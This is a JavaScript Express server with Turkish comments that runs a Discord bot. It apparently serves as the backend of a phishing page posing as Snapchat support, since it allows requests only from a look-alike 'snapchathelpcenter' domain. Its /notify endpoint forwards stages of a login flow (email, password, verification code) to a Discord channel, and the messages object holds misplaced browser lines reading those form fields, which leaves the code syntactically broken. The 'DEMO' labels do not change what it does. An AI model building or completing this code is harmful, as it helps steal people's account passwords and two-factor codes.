import express from "express";
import { Client, GatewayIntentBits, Events } from "discord.js";

const app = express();
const port = process.env.PORT || 3000;
// DEMO CORS AYARI
app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader(
    "Access-Control-Allow-Methods",
    "GET, POST, OPTIONS"
  );
  res.setHeader(
    "Access-Control-Allow-Headers",
    "Content-Type"
  );

  if (req.method === "OPTIONS") {
    console.log("CORS OPTIONS isteği alındı");
    return res.sendStatus(204);
  }

  console.log("Gelen istek:", req.method, req.path);
  next();
});
app.use(express.json());


const allowedOrigins = [
  "https://snapchathelpcenter.gt.tc/"
];

app.use((req, res, next) => {
  const origin = req.headers.origin;

  if (allowedOrigins.includes(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");
    res.setHeader("Access-Control-Max-Age", "86400");
    res.setHeader("Vary", "Origin");
  }

  if (req.method === "OPTIONS") {
    return res.sendStatus(204);
  }

  next();
});


// Discord bot
const bot = new Client({
  intents: [GatewayIntentBits.Guilds]
});

let botReady = false;

bot.once(Events.ClientReady, (client) => {
  botReady = true;
  console.log(`${client.user.tag} çevrimiçi!`);
});
bot.on("shardReady", (id) => {
  console.log("SHARD HAZIR:", id);
});

bot.on("shardError", (error) => {
  console.error("SHARD HATASI:", error);
});

bot.on("shardDisconnect", (event, id) => {
  console.log("SHARD KOPTU:", id, event.code);
});

bot.on("shardReconnecting", (id) => {
  console.log("SHARD YENİDEN BAĞLANIYOR:", id);
});

// Ana sayfa kontrolü
app.get("/", (_req, res) => {
  res.send("Aleyna demo bot service is running!");
});

// Demo bildirimleri
app.post("/notify", async (req, res) => {
  const { stage } = req.body ?? {};
  console.log("GELEN STAGE:", stage);
console.log("GELEN BODY:", req.body);

const messages = {
  page_opened: "👀 Yeni Kullanıcı Giriş Yaptı Eposta: ",
  first_step: "🆕 DEMO: İlk aşama tamamlandı.",
  password_step: "🔐 DEMO: Parola aşaması tamamlandı.",
  completed: "✅ DEMO: Üç aşamalı test tamamlandı."
  const veri = document.getElementById("email").value;
  const veri = document.getElementById("password").value;
  const veri = document.getElementById("code").value;
};

  

  if (!Object.hasOwn(messages, stage)) {
    return res.status(400).json({
      error: "Invalid demo stage"
    });
  }

  if (!botReady) {
    return res.status(503).json({
      error: "Bot is not ready"
    });
  }

  try {
    const channel = await bot.channels.fetch(
      process.env.DISCORD_CHANNEL_ID
    );

    if (!channel || !channel.isTextBased() || !channel.send) {
      return res.status(404).json({
        error: "Channel not found"
      });
    }

    await channel.send(messages[stage]);

    return res.sendStatus(204);

  } catch (error) {
    console.error("Discord error:", error);

    return res.status(500).json({
      error: "Message could not be sent"
    });
  }
});

// Sunucuyu başlat
app.listen(port, () => {
  console.log(`Server running on ${port}`);
});

// Discord bağlantısı
console.log("1 - Bot giriş işlemi başlıyor");


bot.on("warn", (info) => {
  console.log("[DISCORD WARN]", info);
});

bot.on("error", (error) => {
  console.error("[DISCORD ERROR]", error);
});

bot.on("shardError", (error) => {
  console.error("[SHARD ERROR]", error);
});

bot.on("shardDisconnect", (event) => {
  console.log("[SHARD DISCONNECT]", event.code);
});

bot.on("shardReconnecting", () => {
  console.log("[DISCORD] Yeniden bağlanıyor...");
});

console.log("1 - Bot giriş işlemi başlıyor");

const token = process.env.DISCORD_BOT_TOKEN?.trim();

console.log("Token uzunluğu:", token?.length ?? 0);
console.log("Token boş mu:", !token);



bot.login(token)
  .then(() => {
    console.log("Discord bağlantısı başarılı!");
  })
  .catch((error) => {
    console.error("Discord bağlantı hatası:", error.message);
  });
